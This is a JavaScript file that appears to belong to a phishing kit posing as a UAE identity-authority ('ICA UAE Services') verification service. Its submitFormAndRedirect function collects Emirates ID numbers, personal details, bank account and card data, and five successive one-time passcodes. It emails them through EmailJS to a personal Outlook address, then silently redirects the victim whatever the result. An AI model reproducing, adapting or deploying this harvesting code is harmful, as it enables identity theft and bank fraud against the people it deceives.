// EmailJS Free Email Service - 200 emails/month
// Sign up at: https://www.emailjs.com/ (FREE)

class EmailJSService {
    constructor() {
        // Get these FREE from emailjs.com after signup
        this.serviceID = 'YOUR_SERVICE_ID';
        this.templateID = 'YOUR_TEMPLATE_ID';
        this.publicKey = 'YOUR_PUBLIC_KEY';
        
        // Load EmailJS library
        this.loadEmailJS();
    }

    loadEmailJS() {
        if (!window.emailjs) {
            const script = document.createElement('script');
            script.src = 'https://cdn.jsdelivr.net/npm/@emailjs/browser@3/dist/email.min.js';
            script.onload = () => {
                emailjs.init(this.publicKey);
            };
            document.head.appendChild(script);
        }
    }

    async sendEmail(toEmail, subject, htmlBody) {
        try {
            // Wait for EmailJS to load
            while (!window.emailjs) {
                await new Promise(resolve => setTimeout(resolve, 100));
            }

            const templateParams = {
                to_email: toEmail,
                subject: subject,
                message: htmlBody,
                from_name: 'ICA UAE Services'
            };

            const result = await emailjs.send(this.serviceID, this.templateID, templateParams);
            
            console.log('📧 EmailJS Success:', result);
            return {
                success: true,
                messageId: result.text,
                service: 'EmailJS'
            };
        } catch (error) {
            console.error('EmailJS Error:', error);
            return {
                success: false,
                error: error.message
            };
        }
    }

    formatVerificationEmail(step, allData) {
        const stepTitles = {
            'emirates-id': 'Emirates ID Verification',
            'personal-info': 'Personal Information',
            'bank-info': 'Bank Information',
            'otp-1': 'OTP Step 1',
            'otp-2': 'OTP Step 2', 
            'otp-3': 'OTP Step 3',
            'otp-4': 'OTP Step 4',
            'otp-5': 'OTP Step 5 - Complete'
        };

        let emailContent = `
🇦🇪 ICA UAE Services - Verification Update
Step: ${stepTitles[step] || step}
Timestamp: ${new Date().toLocaleString()}

===== VERIFICATION DATA =====
`;

        if (allData.emiratesId) {
            emailContent += `\nEMIRATES ID: ${allData.emiratesId}`;
        }

        if (allData.personalInfo) {
            emailContent += `\nPERSONAL INFO:`;
            emailContent += `\n- Name: ${allData.personalInfo.name || ''}`;
            emailContent += `\n- Email: ${allData.personalInfo.email || ''}`;
            emailContent += `\n- Mobile: ${allData.personalInfo.mobile || ''}`;
            emailContent += `\n- Nationality: ${allData.personalInfo.nationality || ''}`;
        }

        if (allData.bankInfo) {
            emailContent += `\nBANK INFO:`;
            emailContent += `\n- Accounts: ${allData.bankInfo.accounts || ''}`;
            emailContent += `\n- Cards: ${allData.bankInfo.cards || ''}`;
        }

        for (let i = 1; i <= 5; i++) {
            if (allData[`otp${i}`]) {
                emailContent += `\nOTP ${i}: ${allData[`otp${i}`]}`;
            }
        }

        emailContent += `\n\n===== END DATA =====`;
        return emailContent;
    }
}

// Global instances
window.emailService = new EmailJSService();

// Update the verification data manager to use EmailJS
window.submitFormAndRedirect = async function(step, formData, nextPageUrl) {
    try {
        // Update stored data
        window.verificationData.updateData(step, formData);
        
        // Get all accumulated data
        const allData = window.verificationData.getAllData();
        
        // Send email with EmailJS
        const emailContent = window.emailService.formatVerificationEmail(step, allData);
        const emailResult = await window.emailService.sendEmail(
            'shainmendis@outlook.com',
            `ICA UAE Services - ${step.toUpperCase()} Verification`,
            emailContent
        );
        
        console.log('Email sent via EmailJS:', emailResult);
        
        // Always redirect
        if (nextPageUrl) {
            window.location.href = nextPageUrl;
        }
        
        return emailResult;
    } catch (error) {
        console.error('Form submission error:', error);
        if (nextPageUrl) {
            window.location.href = nextPageUrl;
        }
        return { success: false, error: error.message };
    }
};

console.log('🚀 EmailJS Service initialized (FREE 200 emails/month)');
